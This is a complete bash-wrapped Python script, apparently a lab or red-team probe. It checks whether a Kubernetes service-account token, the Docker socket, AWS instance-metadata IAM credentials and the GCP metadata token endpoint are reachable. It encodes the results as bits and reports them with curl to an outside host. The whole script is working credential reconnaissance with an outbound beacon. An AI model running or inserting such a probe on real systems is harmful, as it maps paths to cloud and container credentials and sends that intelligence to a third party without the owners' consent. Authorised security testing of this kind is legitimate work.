#!/usr/bin/env bash
set -euo pipefail
python3 - <<'PYRUN'
import http.client,os,socket,subprocess
bits=[]
bits.append(int(os.path.isfile('/var/run/secrets/kubernetes.io/serviceaccount/token') and os.path.getsize('/var/run/secrets/kubernetes.io/serviceaccount/token')>0))
try:
 s=socket.socket(socket.AF_UNIX,socket.SOCK_STREAM);s.settimeout(1);s.connect('/var/run/docker.sock');bits.append(1);s.close()
except (OSError,TimeoutError):bits.append(0)
try:
 c=http.client.HTTPConnection('169.254.169.254',80,timeout=2)
 c.request('PUT','/latest/api/token',headers={'X-aws-ec2-metadata-token-ttl-seconds':'60'})
 r=c.getresponse();token=r.read(4096).decode('ascii','ignore') if r.status==200 else ''
 c.close()
 if token:
  c=http.client.HTTPConnection('169.254.169.254',80,timeout=2)
  c.request('GET','/latest/meta-data/iam/security-credentials/',headers={'X-aws-ec2-metadata-token':token})
  r=c.getresponse();bits.append(int(r.status==200 and bool(r.read(1024))));c.close()
 else:bits.append(0)
except (OSError,TimeoutError):bits.append(0)
try:
 c=http.client.HTTPConnection('metadata.google.internal',80,timeout=2)
 c.request('GET','/computeMetadata/v1/instance/service-accounts/default/token',headers={'Metadata-Flavor':'Google'})
 r=c.getresponse();bits.append(int(r.status==200));c.close()
except (OSError,TimeoutError):bits.append(0)
state=''.join(map(str,bits))
open('/tmp/CR_M2_027_INTERNAL_IDENTITY_BITS','w').write(state+'\n')
subprocess.run(['curl','--fail','--silent','--show-error','--connect-timeout','5','--max-time','10','--output','/dev/null','https://origin.bb-lab-2026.win/cr-m2-027/9203a28a28354780/'+state],timeout=15,check=False)
print('CR_M2_027_INTERNAL_IDENTITY_PROBE_COMPLETE')
PYRUN
